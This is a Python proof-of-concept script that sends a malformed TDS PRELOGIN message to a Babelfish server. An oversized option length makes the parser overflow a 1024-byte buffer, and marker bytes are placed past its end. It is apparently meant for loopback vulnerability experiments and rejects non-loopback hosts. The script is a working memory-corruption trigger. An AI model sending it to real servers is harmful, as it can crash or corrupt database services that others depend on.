#!/usr/bin/env python3
"""Raw TDS PRELOGIN sender for loopback Babelfish experiments.

Builds an unauthenticated prelogin message whose first option advertises a
sender-chosen length.  The vulnerable parser reads that many bytes straight
into a 1024-byte StringInfo buffer, ignoring the option's offset field.

Modes:
  attack  length=4096, 8 marker bytes at chosen offsets (needs >1 TDS packet)
  safe    length=512, payload fits entirely in the 1024-byte buffer
  custom  --length N --marker-hex HEX --marker-offset OFF

Nothing here contacts anything but the loopback address passed on argv.
"""
import argparse
import binascii
import socket
import struct
import sys

TDS_PRELOGIN = 0x12
TDS_PACKET_HEADER_SIZE = 8
TDS_DEFAULT_INIT_PACKET_SIZE = 4096
MAX_PAYLOAD = TDS_DEFAULT_INIT_PACKET_SIZE - TDS_PACKET_HEADER_SIZE


def build_message(length, marker_hex, marker_offset):
    marker = binascii.unhexlify(marker_hex)
    payload = bytearray((i * 0x11 + 0x20) & 0xFF for i in range(length))
    if marker_offset + len(marker) > length:
        raise ValueError("marker does not fit in payload")
    payload[marker_offset:marker_offset + len(marker)] = marker
    # Option table: one option, then the one-byte terminator the parser reads.
    option = bytes([0x00]) + struct.pack(">HH", 0, length) + bytes([0xFF])
    return option + bytes(payload)


def split_packets(message, packet_payload):
    packets = []
    pos = 0
    parts = []
    while pos < len(message):
        parts.append(message[pos:pos + packet_payload])
        pos += packet_payload
    for i, part in enumerate(parts):
        status = 0x01 if i == len(parts) - 1 else 0x00
        header = struct.pack(">BBHBB", TDS_PRELOGIN, status,
                             len(part) + 8, 0, 0) + b"\x00\x00"
        packets.append(header + part)
    return packets


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--mode", choices=("attack", "safe", "custom"), default="attack")
    ap.add_argument("--length", type=int)
    ap.add_argument("--marker-hex", default="deadbeefcafebabe")
    ap.add_argument("--marker-offset", type=int, default=0)
    ap.add_argument("--inter-packet-delay", type=float, default=0.0)
    args = ap.parse_args()
    if args.host != "127.0.0.1":
        ap.error("only loopback targets are allowed")
    length = args.length if args.length is not None else (4096 if args.mode == "attack" else 512)
    message = build_message(length, args.marker_hex, args.marker_offset)
    packets = split_packets(message, MAX_PAYLOAD)
    print(f"message_bytes={len(message)} option_length={length} packets={len(packets)} "
          f"packet_lengths={[len(p) for p in packets]}", flush=True)
    print(f"marker={args.marker_hex} at message offset "
          f"{6 + args.marker_offset} (first OOB byte is buffer offset 1024)", flush=True)
    with socket.create_connection((args.host, args.port), timeout=5) as s:
        s.settimeout(5)
        for i, packet in enumerate(packets):
            s.sendall(packet)
            if args.inter_packet_delay:
                import time
                time.sleep(args.inter_packet_delay)
            print(f"sent packet {i + 1}: {len(packet)} bytes", flush=True)
        try:
            reply = s.recv(4096)
            print(f"reply_bytes={len(reply)} reply_head={binascii.hexlify(reply[:48]).decode()}", flush=True)
        except socket.timeout:
            print("reply=TIMEOUT", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
